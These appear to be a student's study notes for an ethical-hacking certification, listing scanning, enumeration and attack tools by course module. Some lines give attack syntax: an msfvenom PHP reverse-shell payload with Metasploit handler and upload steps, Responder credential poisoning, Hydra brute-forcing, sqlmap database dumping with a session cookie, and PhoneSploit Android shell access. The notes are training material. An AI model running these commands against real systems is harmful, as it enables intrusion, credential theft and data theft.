Module2 - Footprinting and Reconnaissance:
	
Module3 - Scanning Networks:
	- Host Discovery:
		○ Nmap (Linux)
			§ https://www.stationx.net/nmap-cheat-sheet/
		○ Zenmap (Windows)
			§ Uses same switches as Nmap
			§ Good for initial as it maintains the session within GUI
		○ Angry IP Scanner
	
Module4 - Enumeration:
	- NetBIOS:
		○ Nmap - NSE
		○ NetBIOS Enumerator
	- SNMP:
		○ SnmpWalk
		○ NMAP
	- LDAP:
		○ ADExplorer - Useful to find users within a LDAP Forest
			§ Connect to --> Server you want to connect to
			§ User / Password
	- DNS:
		○ NMAP
		○ Zone Transfer
	- SMTP Enumeration:
		○ NMAP
	- RPC / SMB / FTP
		○ NetScanTools Pro
		○ Nmap

Module5 - Vulnerability Analysis:
	- :

Module6 - System Hacking:
	- Steganography
		○ SNOW (file steganography)
			§ Encrypt --> Snow.exe -C -p (password) -m (message) (original file name) (concealed file name)
			§ Decrypt --> Snow.exe -C -p (password) (concealing file)
		○ OpenStego
			§ Hide data within an image
	- Responder LLMNB
		○ Responder -I <interface name>
		○ Will poison requests and capture login information.
		
	- JohntheRipper -- JtR Hash cracking.  Determines the type of hash on it's own
		○ John (path to file containing hash)

	- L0phtCrack  (Crack remote or local system accounts)
		○ Run the tool and specify the server that you'd like to get the data from
		
		
			
		
	
Module7 - Malware Threats:
	- :
	
Module8 - Sniffing:
	- :
	
Module9 - Social Engineering:
	- :
	
Module10 - Denial of Service:
	- :

Module11 - Session Hijacking:
	- :
	
Module12 - Evading IDS, Firewalls, and Honeypots:
	- :
	
Module13 - Hacking Web Servers:
	- Hydra  (brute-force tool)
		○ Hydra -L (username file) -P (password file) (protocol)://(server)
			§ -l if the username is known
			§ -p if the password is known
			§ -vv for verbose output
	
Module14 - Hacking Web Applications:
	- WPScan 
		○ Wpscan --url (wordpress site)
			§ -u --> username
			§ -P --> password file to enumerate
	- OWASP Zap  WebProxy tool and app vulnerability scanner
	
Module15 - SQL Injections:
	- SQLMap -->
		○ Sqlmap --url="(FULL URL WITH PROPER SPELLING)" --cookie="(COOKIE VALUES)" --dump
		○ For DVWA the cookie was "PHPSESSID=<get cookie from browser> and security=low"
	
Module16 - Hacking Wireless Networks:
	- :
	
Module17 - Hacking Mobile Platforms:
	- PhoneSploit  (Force starting applications, and ability to connect to android devices.)
		○ Start with python3 phonesploit.py
		○ Enter IP address of device to connect to (gather through normal enumeration means)
		○ 4 to access shell
		○ Photos or Downloads are located under "/mnt/sdcard/"
	
Module18 - IoT and OT Hacking:
	- :
	
Module19 - Cloud Computing:
	- :

Module20 - Cryptography:
	- Hashing Tools:
		○ HashCalc - Hashes the file in a number of different formats.
		○ MD5 Calculator - Compare MD5 hashes from files (Windows App)
		○ HashMyFiles - Combination of the previous two.  Quickly compare the hashes across multiple files at the same time.
		○ BCTextEncoder (encodes or decodes plain text)
	- Self-Signed Certs
		○ Creating a cert and adding it to IIS
	- Email Encryption
		○ RMail
	- Drive Encryption:
		○ VeraCrypt  - allows for the encryption of a drive volume.  Can mount and detach as required (Windows App)
		○ Bitlocker Drive Encryption
		○ Rohos Disk Encryption
	- Cryptoanalysis Tools
		○ CryptTool --> analyze, encrypt / decrypt a file
		○ AlphaPeeler --> teaching aid

Notes:

Finding hidden files on Windows:
	- Powershell --> ls -force

Wireshark:
	- To see how many connections were made as part of a DDoS.
		○ Open PCAP, 
RDP:
	- From Windows
		○ Run - > RDC
		○ Enter name of comuter

Getting MySQL Version:
	- Nmap, you can get the version by using the -sV switch

Msfvenom (create payload for php servers and to be controlled within Metasploit):
	- msfvenom -p php/meterpreter/reverse_tcp LHOST=[Local IP Address] LPORT=[Listening Port]  -f raw > <file>.php
	
	- From the listening box:
		○ Open metasploit --> msfconsole
		○ Use exploit/multi/handler
			§ Set lhost --> listening host
			§ Set lport --> lisetening port
			§ Set payload --> php/meterpreter/reverse_tcp
			§ Exploit
	- Once the system is listening open site, upload the file and navigate to the file. You'll get the access of the user

Enumerating local users
	Start -> Run ->lusrmgr.msc
	Expand "Local Users and Group"
	Compare list
	
For covert tcp, look in Wireshark.  Filter on the sending IP address and then create the message by moving down line by line.